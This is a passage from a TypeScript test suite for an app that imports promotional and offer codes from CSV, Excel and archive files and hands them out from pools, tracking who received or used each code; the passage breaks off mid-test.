import { strToU8, zipSync, gzipSync } from "fflate";
import { afterEach, describe, expect, it, vi } from "vitest";
import { countCodes, readCodes, readCodeText, titleFrom } from "../src/core/codelist";
import { addCodes, changeCodes, codesToCsv, codesToPaste, expiryText, findCodes, giveCodes, linkFor, markCodes, MAX_CODES, mergeCode, mergeCodes, messageFor, outlook, settleTwice, tidyCodes, UNDATED, viewAll, viewPool, type Code, type Gift, type KeptCode } from "../src/core/codes";
import { addDays, dateKey } from "../src/core/dates";
import { healthScore } from "../src/core/health";
import { toCsv } from "../src/core/importers";
import { searchItems } from "../src/core/search";
import * as V from "../src/core/vault";
import { device, FakeGitHub, login, MASTER } from "./helpers";

const DAY = 86_400_000;
const NOW = new Date(2027, 2, 10, 12).getTime();
const file = (name: string, text: string) => ({ name, data: strToU8(text) });
const LETTERS = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789";
// The same every time, and all different.
const code = (n: number) => {
  let seed = n;
  return Array.from({ length: 18 }, () => {
    seed = (Math.imul(seed ^ (seed >>> 15), 0x2c1b3c6d) + 0x9e3779b9) | 0;
    return LETTERS[(seed >>> 9) & 31];
  }).join("");
};
const many = (n: number) => Array.from({ length: n }, (_, i) => code(i + 1));
const apple = (c: string) => `https://apps.apple.com/redeem?ctx=offercodes&id=6470001234&code=${c}`;
const pool = (v: V.Vault, extra: Partial<V.Draft> = {}) => V.saveItem(v, { kind: "codes", title: "Harbor app, 1 month free", ...extra }, undefined, NOW).id;
const vault = () => V.emptyVault({});

describe("reading a list of codes", () => {
  it("takes one code per line, with or without a heading", () => {
    const codes = many(500);
    expect(readCodeText(codes.join("\r\n") + "\r\n")).toMatchObject({ codes: codes.map((c) => ({ code: c })), doubles: 0, skipped: [] });
    for (const head of ["Code", "Offer Codes", "Promotion code", "COD"]) expect(readCodeText([head, ...codes].join("\n")).codes).toHaveLength(500);
    // A heading that nobody has heard of is still no code.
    expect(readCodeText(["Harbor app winter", ...codes].join("\n")).codes).toHaveLength(500);
  });

  it("takes the links of the App Store and keeps what they share once", () => {
    const codes = many(500);
    for (const text of [codes.map(apple).join("\n"), ["URL", ...codes.map(apple)].join("\n"), codes.map((c) => `${c},${apple(c)}`).join("\n"), ["Code,Redemption URL", ...codes.map((c) => `${c},${apple(c)}`)].join("\n"), ["Redemption URL;Code", ...codes.map((c) => `${apple(c)};${c}`)].join("\n")]) {
      const list = readCodeText(text);
      expect(list.link).toBe("https://apps.apple.com/redeem?ctx=offercodes&id=6470001234&code={code}");
      expect(list.codes).toEqual(codes.map((c) => ({ code: c })));
    }
  });

  it("finds the code in links of any other shape", () => {
    expect(readCodeText("https://shop.example/r/AB12CD\nhttps://shop.example/r/EF34GH")).toMatchObject({ link: "https://shop.example/r/{code}", codes: [{ code: "AB12CD" }, { code: "EF34GH" }] });
    expect(readCodeText("https://play.google.com/redeem?code=X7Y8Z9W1Q2")).toMatchObject({ link: "https://play.google.com/redeem?code={code}", codes: [{ code: "X7Y8Z9W1Q2" }] });
    const mixed = readCodeText("https://a.example/?voucher=AAA111\nhttps://b.example/?voucher=BBB222");
    expect(mixed.link).toBeUndefined();
    expect(mixed.codes).toEqual([{ code: "AAA111", link: "https://a.example/?voucher=AAA111" }, { code: "BBB222", link: "https://b.example/?voucher=BBB222" }]);
  });

  it("knows who has a code, and which ones were used", () => {
    const list = readCodeText(["No.,Promo code,Status,Email,Redeemed on,Expiration date", `1,${code(1)},Redeemed,ana@mail.ro,2027-02-03,2027-06-30`, `2,${code(2)},Sent,dan@mail.ro,,2027-06-30`, `3,${code(3)},Not used,,,2027-06-30`].join("\n"));
    expect(list.codes).toMatchObject([
      { code: code(1), to: "ana@mail.ro", used: new Date(2027, 1, 3, 12).getTime(), expires: "2027-06-30" },
      { code: code(2), to: "dan@mail.ro", expires: "2027-06-30" },
      { code: code(3), expires: "2027-06-30" },
    ]);
    expect(list.codes[1]).toHaveProperty("at");
    expect(list.codes[1]).not.toHaveProperty("used");
    expect(list.codes[2]).toEqual({ code: code(3), expires: "2027-06-30" });
  });

  it("never mistakes numbers, words, addresses or dates for codes", () => {
    const list = readCodeText(["1;Ana Pop;07700900456;2027-01-05;AB3-9XK-22Q", "2;Dan Ene;07700900457;2027-01-06;CD4-8YL-33R", "3;Ion Rus;07700900458;2027-01-07;EF5-7ZM-44S"].join("\n"));
    expect(list.codes.map((c) => c.code)).toEqual(["AB3-9XK-22Q", "CD4-8YL-33R", "EF5-7ZM-44S"]);
    expect(readCodeText("Dear all,\nthanks for the lovely evening.\nSee you soon").codes).toEqual([]);
    expect(() => readCodes(file("notes.txt", "milk\nbread"))).toThrow("No codes were found");
  });

  it("reads several on a line, and names written next to them", () => {
    expect(readCodeText("AB12CD34, EF56GH78, IJ90KL12").codes.map((c) => c.code)).toEqual(["AB12CD34", "EF56GH78", "IJ90KL12"]);
    const said = readCodeText("Your codes for the winter offer:\n\nAB12CD34 - Ana\nEF56GH78 for Dan Ene\nIJ90KL12\n\nThanks!");
    expect(said.codes).toMatchObject([{ code: "AB12CD34", to: "Ana" }, { code: "EF56GH78", to: "Dan Ene" }, { code: "IJ90KL12" }]);
    expect(said.codes[2]).toEqual({ code: "IJ90KL12" });
    expect(said.skipped).toEqual(["Your codes for the winter offer:", "Thanks!"]);
  });

  it("counts doubles, skips lines about the offer and reads dates in their own order", () => {
    const list = readCodeText(["Harbor app", "Created 1 March 2027", "", "Code,Expires", `${code(1)},4/5/2027`, `${code(2)},4/25/2027`, `${code(1)},4/5/2027`].join("\n"));
    expect(list).toMatchObject({ doubles: 1, codes: [{ code: code(1), expires: "2027-04-05" }, { code: code(2), expires: "2027-04-25" }] });
    // Nothing tells whether this is May or April, so it is left out.
    expect(readCodeText(`Code,Expires\n${code(1)},4/5/2027`).codes).toEqual([{ code: code(1) }]);
  });

  it("keeps codes with spaces, small letters and signs when a header names them", () => {
    expect(readCodeText("Voucher,Name\nsummer sale 5,Ana\nfree/fish+1,").codes).toMatchObject([{ code: "summer sale 5", to: "Ana" }, { code: "free/fish+1" }]);
    expect(readCodeText(["qwertyuiop", "asdfghjklz", "zxcvbnmqwe", "poiuytrewq", "lkjhgfdsaz"].join("\n")).codes).toHaveLength(5);
  });

  it("opens Excel, ZIP and GZ files", () => {
    const sheet = `<?xml version="1.0"?><worksheet xmlns="x"><sheetData><row r="1"><c r="A1" t="s"><v>0</v></c><c r="C1" t="s"><v>1</v></c><c r="D1" t="inlineStr"><is><t>Given to</t></is></c></row><row r="2"><c r="A2" t="s"><v>2</v></c><c r="C2" s="1"><v>46568</v></c><c r="D2" t="inlineStr"><is><t>Ana &amp; Dan</t></is></c></row><row r="3"><c r="A3" t="s"><v>3</v></c><c r="C3" s="1"><v>46568</v></c></row></sheetData></worksheet>`;
    const strings = `<sst xmlns="x"><si><t>Code</t></si><si><t>Expires</t></si><si><t>${code(1)}</t></si><si><r><t>${code(2).slice(0, 5)}</t></r><r><t>${code(2).slice(5)}</t></r></si></sst>`;
    const styles = `<styleSheet xmlns="x"><cellXfs count="2"><xf numFmtId="0"/><xf numFmtId="14"/></cellXfs></styleSheet>`;
    const xlsx = zipSync({ "[Content_Types].xml": strToU8("<x/>"), "xl/workbook.xml": strToU8("<x/>"), "xl/sharedStrings.xml": strToU8(strings), "xl/styles.xml": strToU8(styles), "xl/worksheets/sheet1.xml": strToU8(sheet) });
    expect(readCodes({ name: "Winter codes.xlsx", data: xlsx })).toMatchObject({ title: "Winter", codes: [{ code: code(1), expires: "2027-06-30", to: "Ana & Dan" }, { code: code(2), expires: "2027-06-30" }] });

    const list = strToU8(many(30).map(apple).join("\n"));
    for (const [name, data] of [["OfferCodes.zip", zipSync({ "HarborApp_1-month-free_codes.csv": list, "__MACOSX/._x.csv": strToU8("junk") })], ["HarborApp_1-month-free_codes.csv.gz", gzipSync(list)]] as const)
      expect(readCodes({ name, data })).toMatchObject({ title: "HarborApp 1 month free", link: apple("{code}"), codes: many(30).map((c) => ({ code: c })) });
    // Two files in one archive, such as two batches.
    expect(readCodes({ name: "all.zip", data: zipSync({ "a.txt": strToU8(many(3).join("\n")), "b.txt": strToU8([code(3), code(4)].join("\n")) }) })).toMatchObject({ doubles: 1, codes: many(4).map((c) => ({ code: c })) });
  });

  it("reads every sheet of a workbook, and what its name says", () => {
    const row = (...cells: (string | number)[]) => `<row>${cells.map((v) => (typeof v === "number" ? `<c s="1"><v>${v}</v></c>` : `<c t="inlineStr"><is><t>${v}</t></is></c>`)).join("")}</row>`;
    const sheet = (...rows: string[]) => strToU8(`<worksheet xmlns="x"><sheetData>${rows.join("")}</sheetData></worksheet>`);
    const book = (names: string[], extra = "") => ({
      "xl/workbook.xml": strToU8(`<workbook xmlns="x" xmlns:r="y">${extra}<sheets>${names.map((name, i) => `<sheet name="${name}" sheetId="${i + 1}" r:id="rId${i + 1}"/>`).join("")}</sheets></workbook>`),
      // The files are not in the order of the sheets.
      "xl/_rels/workbook.xml.rels": strToU8(`<Relationships xmlns="z">${names.map((_, i) => `<Relationship Id="rId${i + 1}" Type="t" Target="${i % 2 ? "/xl/" : ""}worksheets/sheet${names.length - i}.xml"/>`).join("")}</Relationships>`),
      "xl/styles.xml": strToU8(`<styleSheet xmlns="x"><cellXfs><xf numFmtId="0"/><xf numFmtId="14"/></cellXfs></styleSheet>`),
    });
    const lines = (from: number, to: number) => many(to).slice(from).map((c) => row(c, 46568));
    const data = zipSync({
      ...book(["How to", "Unused", "Used codes"]),
      "xl/worksheets/sheet3.xml": sheet(row("Give one code to each person"), row("A code looks like this: ABCD1234EFGH"), row("Then write it down in the last sheet")),
      "xl/worksheets/sheet2.xml": sheet(row("Code", "Expires"), ...lines(0, 5)),
      "xl/worksheets/sheet1.xml": sheet(row("Code", "Expires"), ...lines(3, 7)),
    });
    const { codes, tells } = readCodes({ name: "Winter.xlsx", data });
    expect(codes.map((c) => [c.code, c.used])).toEqual(many(7).map((c, i) => [c, i < 3 ? undefined : UNDATED]));
    expect(new Set(codes.map((c) => c.expires))).toEqual(new Set(["2027-06-30"]));
    expect(tells).toEqual({ given: true, used: true });
    // Old Macs count from 1904, and 16 digits are more than Excel can keep.
    const old = zipSync({ ...book(["Codes"], `<workbookPr date1904="1"/>`), "xl/worksheets/sheet1.xml": sheet(row("Code", "Expires"), row("AB12", 45106), `<row><c><v>1234567890123450</v></c></row>`) });
    expect(readCodes({ name: "x.xlsx", data: old })).toMatchObject({ codes: [{ code: "AB12", expires: "2027-06-30" }], spoiled: 1 });
    // The same for the names of files.
    const files = zipSync({ "unused.csv": strToU8(many(3).join("\n")), "used-codes.csv": strToU8(many(5).slice(3).join("\n")) });
    expect(readCodes({ name: "codes.zip", data: files }).codes.map((c) => c.used)).toEqual([undefined, undefined, undefined, UNDATED, UNDATED]);
    expect(readCodes(file("Unused codes.csv", many(3).join("\n")))).toEqual({ codes: many(3).map((c) => ({ code: c })), doubles: 0, spoiled: 0, skipped: [], title: undefined });
  });

  it("reads no column that Excel does not have, and no table without an end", () => {
    const cell = (place: string, text: string) => `<c r="${place}" t="inlineStr"><is><t>${text}</t></is></c>`;
    const sheet = (rows: string[]) => strToU8(`<worksheet><sheetData>${rows.map((row) => `<row>${row}</row>`).join("")}</sheetData></worksheet>`);
    const book = (...sheets: string[][]) => ({ name: "x.xlsx", data: zipSync({ "[Content_Types].xml": strToU8("<x/>"), ...Object.fromEntries(sheets.map((rows, i) => [`xl/worksheets/sheet${i + 1}.xml`, sheet(rows)])) }) });
    expect(readCodes(book([cell("A1", "Code"), cell("A2", code(1)) + cell("ZZZZZ2", "far")])).codes).toEqual([{ code: code(1) }]);
    // A cell far to the right needs room for all those before it, and here each row has one.
    const wide = many(200).map((c, i) => cell(`A${i + 1}`, c) + cell(`XFD${i + 1}`, "x"));
    expect(() => readCodes(book(wide, wide))).toThrow("too large");
  });

  it("names a pool after its file only when the name says something", () => {
    expect(titleFrom("Pro_plan-3-months offer codes (2).csv")).toBe("Pro plan 3 months");
    for (const name of ["codes.csv", "OfferCodes_20270310.csv", "1700000000.txt", "Book1.xlsx", "export.csv"]) expect(titleFrom(name)).toBeUndefined();
  });

  it("reads 25,000 codes at once", () => {
    const started = Date.now();
    expect(readCodeText(many(25_000).map((c) => `${c},${apple(c)}`).join("\n")).codes).toHaveLength(25_000);
    expect(Date.now() - started).toBeLessThan(4000);
  });
});

// What was given or used must never come in as free, or it goes out a second time.
describe("reading what a list says about its codes", () => {
  const short = (text: string) =>
    readCodeText(text).codes.map((c) => [c.code, c.used !== undefined ? "used" : c.at !== undefined ? "given" : "free", c.to, c.expires].filter(Boolean).join(" "));

  it("knows headings that nobody listed", () => {
    for (const head of ["Promo codes", "Voucher codes", "Game keys", "Keys", "Cod promoțional", "Winter offer codes", "Gutscheincode"])
      expect(short(`${head},Used,Given to,Expires\nAB12CD34,yes,Ana,2027-06-01\nEF56GH78,no,,2027-06-01`)).toEqual(["AB12CD34 used Ana 2027-06-01", "EF56GH78 free 2027-06-01"]);
    expect(short("Cod;Situația;Valabil până la\nAB12CD34;folosit;31.12.2027\nEF56GH78;liber;31.12.2027")).toEqual(["AB12CD34 used 2027-12-31", "EF56GH78 free 2027-12-31"]);
    expect(short("offerCode,isUsed,expiresAt\nAB12CD34,false,2027-06-01T00:00:00Z\nEF56GH78,true,2027-06-01T00:00:00Z")).toEqual(["AB12CD34 free 2027-06-01", "EF56GH78 used 2027-06-01"]);
    expect(short("Code,Redeemed by,Redeemed on\nAB12CD34,Ana,2027-01-03\nEF56GH78,,")).toEqual(["AB12CD34 used Ana", "EF56GH78 free"]);
    // And needs none when the cells speak for themselves.
    expect(short("AB12CD34,used,ana@mail.ro,2027-12-31\nEF56GH78,free,,2027-12-31")).toEqual(["AB12CD34 used ana@mail.ro 2027-12-31", "EF56GH78 free 2027-12-31"]);
  });

  it("knows a no in every form", () => {
    for (const no of ["", "N", "no", "0", "-", "n/a", "none", "false", "nu", "nein", "not yet", "Unused", "Not redeemed yet", "nefolosit"]) expect(short(`Code,Used,Assigned to\nAB12CD34,${no},-\nEF56GH78,x,Ana`)).toEqual(["AB12CD34 free", "EF56GH78 used Ana"]);
    expect(short("Code,Status\nAA11BB22,Already used\nCC33DD44,Folosită\nEE55FF66,Active\nGG77HH88,Sent")).toEqual(["AA11BB22 used", "CC33DD44 used", "EE55FF66 free", "GG77HH88 given"]);
    // One that is over is not given to anybody.
    expect(readCodeText("Code,Status\nAA11BB22,Expired\nCC33DD44,Revoked").codes).toEqual([{ code: "AA11BB22", expires: dateKey() }, { code: "CC33DD44", expires: dateKey() }]);
  });

  it("does not take the number of a card or a heading for the code", () => {
    expect(short("Serial Number,Code,Value\n1000000001,AB12CD34,50\n1000000002,EF56GH78,50\n1000000003,IJ90KL12,50")).toEqual(["AB12CD34 free", "EF56GH78 free", "IJ90KL12 free"]);
    expect(readCodeText("Serial Number,PIN\n6006491234567890,1234\n6006491234567891,5678")).toMatchObject({ codes: [{ code: "1234" }, { code: "5678" }], notes: ['Not kept: "Serial Number".'] });
    expect(readCodeText("Offer Code,Backup Code\nAB12CD34,ZZ12CD34\nEF56GH78,ZZ56GH78").notes).toEqual(['"Backup Code" could hold codes, too. These are from "Offer Code".']);
    for (const head of ["VOUCHERE", "CUPOANE", "LISTA"]) expect(short(`${head}\nAB12CD34\nEF56GH78\nIJ90KL12`)).toHaveLength(3);
    expect(short("KEY-ABCDEF\nKEY-GHIJKL\nKEY-MNOPQR\nKEY-STUVWX")).toHaveLength(4);
    // What is the same on every line is no person.
    expect(readCodeText(`Name,Code\n${many(5).map((c) => `One month free,${c}`).join("\n")}`)).toMatchObject({ title: "One month free", codes: many(5).map((c) => ({ code: c })) });
    expect(short("Code,First name,Last name,Email\nAB12CD34,Ana,Pop,ana@mail.ro")).toEqual(["AB12CD34 given Ana Pop, ana@mail.ro"]);
  });

  it("keeps the names next to codes without any heading", () => {
    const named = ["AB12CD34 given Ana Pop", "EF56GH78 given Dan"];
    for (const text of ["AB12CD34\tAna Pop\nEF56GH78\tDan", "Ana Pop;AB12CD34\nDan;EF56GH78", "Ana Pop - AB12CD34\nDan - EF56GH78", "Ana Pop: AB12CD34\nDan: EF56GH78", "AB12CD34 Ana Pop\nEF56GH78 Dan"]) expect(short(text), text).toEqual(named);
    expect(short("AB12CD34\tAna\nEF56GH78\t")).toEqual(["AB12CD34 given Ana", "EF56GH78 free"]);
    for (const text of ["Your code: AB12CD34\nYour code: EF56GH78", "Code 1: AB12CD34\nCode 2: EF56GH78", "1. AB12CD34\n2. EF56GH78", "Salut, codul tau este AB12CD34\nSalut, codul tau este EF56GH78"]) expect(short(text), text).toEqual(["AB12CD34 free", "EF56GH78 free"]);
    // A code on two lines belongs to both people.
    expect(short("Code,Given to\nAB12CD34,Ana\nAB12CD34,Dan\nAB12CD34,Ana")).toEqual(["AB12CD34 given Ana, Dan"]);
  });

  it("reads counts, switches and short dates", () => {
    expect(short("Id,Code,Active,Times Redeemed,Max Redemptions,Expires\nx1,AB12CD34,true,0,1,6/30/27\nx2,EF56GH78,true,1,1,30-Jun-27\nx3,IJ90KL12,true,0,1,46568")).toEqual(["AB12CD34 free 2027-06-30", "EF56GH78 used 2027-06-30", "IJ90KL12 free 2027-06-30"]);
    expect(readCodeText("Code,Active\nAB12CD34,false\nEF56GH78,true").codes).toEqual([{ code: "AB12CD34", expires: dateKey() }, { code: "EF56GH78" }]);
    expect(short("482913\n733182\n190275\n664120")).toHaveLength(4);
    expect(short("1234-56-7890\n4821-33-9042")).toHaveLength(2);
  });

  it("leaves nothing out in silence", () => {
    const notes = (text: string) => readCodeText(text).notes?.join(" ");
    expect(notes("Code,Country\nAB12CD34,RO\nEF56GH78,DE")).toBe('Not kept: "Country".');
    expect(notes("Code,Status\nAB12CD34,Purple\nEF56GH78,Free")).toContain('does not know the status "Purple"');
    expect(notes(`Code,Plan\n${many(6).map((c, i) => `${c},1 ${i % 2 ? "month" : "year"}`).join("\n")}`)).toContain('"Plan" is not the same for all of them.');
    // The random ones are the codes, not the numbers that go up one by one.
    const orders = readCodeText(many(5).map((c, i) => `ORDER-2027-00010${i},${c}`).join("\n"));
    expect(orders).toMatchObject({ codes: many(5).map((c) => ({ code: c })), notes: ['"Column 1" could hold codes, too. These are from "Column 2".'] });
    expect(readCodeText("AB12CD34,EF56GH78\nIJ90KL12,MN34OP56").codes).toHaveLength(4);
  });

  it("does not take other files for lists of codes", () => {
    const binary = { name: "keepass.kdbx", data: Uint8Array.from({ length: 5000 }, (_, i) => (i * 7919) % 256) };
    const json = file("data.json", JSON.stringify(many(9).map((id, i) => ({ id, name: `User ${i}`, mail: `u${i}@mail.ro` })), null, 2));
    for (const one of [binary, json, file("notes.txt", "Wifi: Casa2020\nSerie laptop 5CD1234XYZ\nWindows 11, SHA256, HTTP2\n\nCumpara lapte\nZiua mamei\nSuna la 07700 900 123")]) expect(countCodes(one), one.name).toBe(0);
    expect(countCodes(file("x.csv", many(9).join("\n")))).toBe(9);
    expect(() => readCodes(binary)).toThrow("No codes were found");
  });

  it("says so when Excel spoiled the codes", () => {
    expect(readCodeText('Code\n="0042"\n="AB12"').codes).toEqual([{ code: "0042" }, { code: "AB12" }]);
    expect(readCodeText("Code\n4.82914E+11\n482914000001")).toMatchObject({ codes: [{ code: "482914000001" }], spoiled: 1 });
    expect(readCodeText("Cod;Folosit\n4,82914E+11;nu\n5,82914E+11;nu")).toMatchObject({ codes: [], spoiled: 2 });
    expect(readCodeText(["Code", ...[1, 2, 3, 4, 5].map((n) => `${n}23456789012345${0}`)].join("\n"))).toMatchObject({ codes: [], spoiled: 5 });
    expect(() => readCodes(file("codes.csv", "Code\n4.82914E+11\n5.82914E+11"))).toThrow("without opening and saving it in Excel");
  });

  it("reads the letters of a file that Excel wrote in Romania", () => {
    const old = (text: string) => ({ name: "coduri.csv", data: new Uint8Array([...text].map((c) => ({ ş: 0xba, Ş: 0xaa, ţ: 0xfe, ă: 0xe3, â: 0xe2, î: 0xee })[c] ?? c.charCodeAt(0))) });
    expect(readCodes(old("Cod;Dat lui;Valabil până la\r\nAB12CD34;Ştefan Băluţ;31.12.2027\r\nEF56GH78;;31.12.2027")).codes).toEqual([{ code: "AB12CD34", to: "Ştefan Băluţ", at: UNDATED, expires: "2027-12-31" }, { code: "EF56GH78", expires: "2027-12-31" }]);
  });

  it("knows whether the list itself says what is used", () => {
    expect(readCodeText("AB12CD34\nEF56GH78\nIJ90KL12").tells).toBeUndefined();
    expect(readCodeText("Code,Used\nAB12CD34,no\nEF56GH78,no").tells).toEqual({ given: true, used: true });
    expect(readCodeText("Code,Given to\nAB12CD34,Ana\nEF56GH78,").tells).toEqual({ given: true });
  });
});

describe("a pool of codes", () => {
  it("adds each code once, whatever pool it is in", () => {
    const v = vault();
    const [a, b] = [pool(v), pool(v, { title: "Other" })];
    expect(addCodes(v, a, many(3).map((c) => ({ code: c })), NOW)).toEqual({ added: many(3), known: 0, dated: 0, told: 0, out: 0 });
    expect(addCodes(v, a, many(5).map((c) => ({ code: c })), NOW)).toMatchObject({ added: [code(4), code(5)], known: 3 });
    expect(addCodes(v, b, many(6).map((c) => ({ code: c })), NOW)).toMatchObject({ added: [code(6)], known: 5 });
    V.trashItem(v, a);
    expect(addCodes(v, b, many(3).map((c) => ({ code: c })), NOW).added).toHaveLength(3);
    expect(() => addCodes(v, login().title!, [], NOW)).toThrow("no longer exists");
  });

  it("gives what expires first, never an expired one, and never the same twice", () => {
    const v = vault();
    const id = pool(v);
    addCodes(v, id, [
      { code: "LATE1", expires: "2027-09-01" }, { code: "NONE1" }, { code: "SOON1", expires: "2027-03-20" }, { code: "SOON2", expires: "2027-03-20" },
      { code: "TODAY1", expires: "2027-03-10" }, { code: "OVER1", expires: "2027-01-01" }, { code: "TAKEN1", to: "Ana" },
    ], NOW);
    expect(viewPool(v.items[id]!, NOW)).toMatchObject({ pool: { total: 7, free: 4, given: 1, used: 0, lost: 2, next: 2 }, dates: ["2027-03-20", "2027-09-01"], people: ["Ana"] });
    const order = ["Bob", "", "  Cid  ", "Dan"].map((name) => giveCodes(v, id, [name], NOW + 1000)[0]!);
    expect(order.slice(0, 2).map((c) => c.code).sort()).toEqual(["SOON1", "SOON2"]);
    expect(order.slice(2).map((c) => c.code)).toEqual(["LATE1", "NONE1"]);
    expect(order[2]).toEqual({ code: "LATE1", state: "given", expires: "2027-09-01", to: "Cid", at: NOW + 1000 });
    expect(order[1]).not.toHaveProperty("to");
    expect(() => giveCodes(v, id, ["Eva"], NOW)).toThrow("No code is left");
    expect(v.items[id]!.usedAt).toBe(NOW + 1000);
  });

  it("gives one to each of several people, or none at all", () => {
    const v = vault();
    const id = pool(v);
    addCodes(v, id, many(3).map((c) => ({ code: c })), NOW);
    expect(() => giveCodes(v, id, ["a", "b", "c", "d"], NOW)).toThrow("Only 3 codes are left");
    expect(viewPool(v.items[id]!, NOW).pool.free).toBe(3);
    const given = giveCodes(v, id, ["a", "b", "c"], NOW);
    expect(new Set(given.map((c) => c.code)).size).toBe(3);
    expect(given.map((c) => c.to)).toEqual(["a", "b", "c"]);
  });

  it("does not always start with the same code", () => {
    const first = new Set(Array.from({ length: 12 }, () => {
      const v = vault();
      const id = pool(v);
      addCodes(v, id, many(400).map((c) => ({ code: c })), NOW);
      return giveCodes(v, id, [""], NOW)[0]!.code;
    }));
    expect(first.size).toBeGreaterThan(6);
  });

  it("keeps track of what happens to a code", () => {
    const v = vault();
    const id = pool(v);
    addCodes(v, id, [{ code: "AAA111" }, { code: "BBB222" }], NOW);
    const now = () => viewAll(v.items[id]!, NOW).find((c) => c.code === "AAA111");
    changeCodes(v, id, ["AAA111"], { to: "Ana" }, NOW + 1);
    expect(now()).toEqual({ code: "AAA111", state: "given", to: "Ana", at: NOW + 1 });
    changeCodes(v, id, ["AAA111"], { used: true }, NOW + 2);
    expect(now()).toMatchObject({ state: "used", used: NOW + 2 });
    expect(viewPool(v.items[id]!, NOW).pool).toMatchObject({ free: 1, given: 0, used: 1 });
    changeCodes(v, id, ["AAA111"], { used: false }, NOW + 3);
    expect(now()).toEqual({ code: "AAA111", state: "given", to: "Ana", at: NOW + 1 });
    changeCodes(v, id, ["AAA111"], { used: NOW + 2 }, NOW + 3); // undone, with the day it had
    expect(now()).toMatchObject({ state: "used", used: NOW + 2 });
    changeCodes(v, id, ["AAA111"], { free: true }, NOW + 4);
    expect(now()).toEqual({ code: "AAA111", state: "free" });
    changeCodes(v, id, ["AAA111"], { to: "Ana", given: NOW + 1, used: NOW + 2 }, NOW + 4);
    expect(now()).toEqual({ code: "AAA111", state: "used", to: "Ana", at: NOW + 1, used: NOW + 2 });
    changeCodes(v, id, ["AAA111", "BBB222"], { off: true }, NOW + 5);
    expect(now()).toBeUndefined();
    expect(viewPool(v.items[id]!, NOW).pool).toMatchObject({ total: 0, free: 0 });
    // Brought again, it is still Ana's.
    expect(addCodes(v, id, [{ code: "AAA111", expires: "2027-08-01" }], NOW + 6)).toMatchObject({ added: ["AAA111"], out: 1 });
    expect(now()).toEqual({ code: "AAA111", state: "used", to: "Ana", at: NOW + 1, used: NOW + 2, expires: "2027-08-01" });
    expect(() => giveCodes(v, id, ["Dan"], NOW + 7)).toThrow("No code is left");
    // Marking one as used says that somebody got it.
    changeCodes(v, id, ["BBB222"], { off: false, used: true }, NOW + 8);
    expect(viewPool(v.items[id]!, NOW).pool).toMatchObject({ total: 2, free: 0, given: 0, used: 2 });
  });

  it("does not free a code because its list comes again", () => {
    const v = vault();
    const id = pool(v);
    const list = many(6).map((c) => ({ code: c }));
    addCodes(v, id, list, NOW);
    const out = giveCodes(v, id, ["Ana", "Bob"], NOW + 1);
    // The pool is in the trash now, and its list makes a new one.
    V.trashItem(v, id, NOW + 2);
    const again = pool(v);
    [v.items[id]!.createdAt, v.items[again]!.createdAt] = [NOW, NOW + 2];
    expect(addCodes(v, again, list, NOW + 3)).toMatchObject({ known: 0, out: 2 });
    expect(viewPool(v.items[again]!, NOW).pool).toMatchObject({ total: 6, free: 4, given: 2 });
    expect(viewAll(v.items[again]!, NOW).filter((c) => c.to)).toEqual([...out].sort((a, b) => (a.code < b.code ? -1 : 1)));
    // Taken out and brought again, it still belongs to Ana.
    changeCodes(v, again, [out[0]!.code], { off: true }, NOW + 4);
    expect(addCodes(v, again, list, NOW + 5)).toMatchObject({ added: [out[0]!.code], known: 5, out: 1 });
    expect(viewAll(v.items[again]!, NOW).find((c) => c.code === out[0]!.code)).toMatchObject({ state: "given", to: "Ana" });
    // The old pool comes back: one of the two is left, and nobody got a second code.
    V.restoreItem(v, id, NOW + 6);
    V.tidy(v, NOW + 7);
    expect(V.viewItems(v, NOW).filter((i) => !i.deletedAt)).toMatchObject([{ id, pool: { total: 6, free: 4, given: 2, twice: 0 } }]);
  });

  it("takes over a new date when the same list comes with one", () => {
    const v = vault();
    const id = pool(v);
    addCodes(v, id, [{ code: "AAA111", expires: "2027-03-10" }, { code: "BBB222", expires: "2027-03-10" }], NOW);
    expect(viewPool(v.items[id]!, NOW).pool).toMatchObject({ free: 0, lost: 2 });
    expect(addCodes(v, id, [{ code: "AAA111", expires: "2027-09-01" }, { code: "BBB222" }], NOW + 1)).toEqual({ added: [], known: 2, dated: 1, told: 0, out: 0 });
    expect(viewAll(v.items[id]!, NOW)).toEqual([{ code: "AAA111", expires: "2027-09-01", state: "free" }, { code: "BBB222", expires: "2027-03-10", state: "lost" }]);
  });

  it("believes a list about who has a code, and itself more", () => {
    const v = vault();
    const id = pool(v);
    addCodes(v, id, ["AAA111", "BBB222", "CCC333"].map((c) => ({ code: c })), NOW);
    changeCodes(v, id, ["AAA111"], { to: "Ana" }, NOW + 1);
    const list = [{ code: "AAA111", to: "Somebody else", at: UNDATED, used: NOW + 5 }, { code: "BBB222", to: "Bob", at: NOW - 5 * DAY }, { code: "ZZZ999", to: "Zoe" }];
    expect(markCodes(v, id, list, NOW + 9)).toEqual(["AAA111", "BBB222"]);
    expect(viewAll(v.items[id]!, NOW)).toEqual([{ code: "AAA111", state: "used", to: "Ana", at: NOW + 1, used: NOW + 5 }, { code: "BBB222", state: "given", to: "Bob", at: NOW - 5 * DAY }, { code: "CCC333", state: "free" }]);
    expect(markCodes(v, id, list, NOW + 10)).toEqual([]);
    // The same when the list is added instead: it frees nothing, and marks what it says.
    expect(addCodes(v, id, [{ code: "AAA111" }, { code: "BBB222", used: NOW + 11 }, { code: "CCC333" }], NOW + 12)).toEqual({ added: [], known: 3, dated: 0, told: 1, out: 0 });
    expect(viewAll(v.items[id]!, NOW)).toMatchObject([{ state: "used", to: "Ana" }, { state: "used", to: "Bob", at: NOW - 5 * DAY, used: NOW + 11 }, { state: "free" }]);
  });

  it("knows that a used code without a name belongs to who has it", () => {
    const start = vault();
    const id = pool(start);
    addCodes(start, id, [{ code: "AAA111" }], NOW);
    const [here, there] = [structuredClone(start), structuredClone(start)];
    markCodes(here, id, [{ code: "AAA111", at: UNDATED, used: NOW + 1 }], NOW + 1); // a list of used codes
    changeCodes(there, id, ["AAA111"], { given: true, to: "Bob" }, NOW + 2); // on the phone, offline
    const both = V.mergeVaults(here, there);
    const now = () => viewAll(both.items[id]!, NOW);
    expect(now()).toEqual([{ code: "AAA111", state: "used", to: "Bob", at: NOW + 2, used: NOW + 1 }]);
    changeCodes(both, id, ["AAA111"], { used: false }, NOW + 3);
    // Now somebody else has it, too, as far as anybody knows.
    expect(now()).toMatchObject([{ state: "given", twice: true }]);
    changeCodes(both, id, ["AAA111"], { used: true }, NOW + 4);
    changeCodes(both, id, ["AAA111"], { free: NOW + 2 }, NOW + 5);
    expect(now()).toEqual([{ code: "AAA111", state: "free" }]);
  });

  it("does not hand a certain code to a second person", () => {
    const v = vault();
    const id = pool(v);
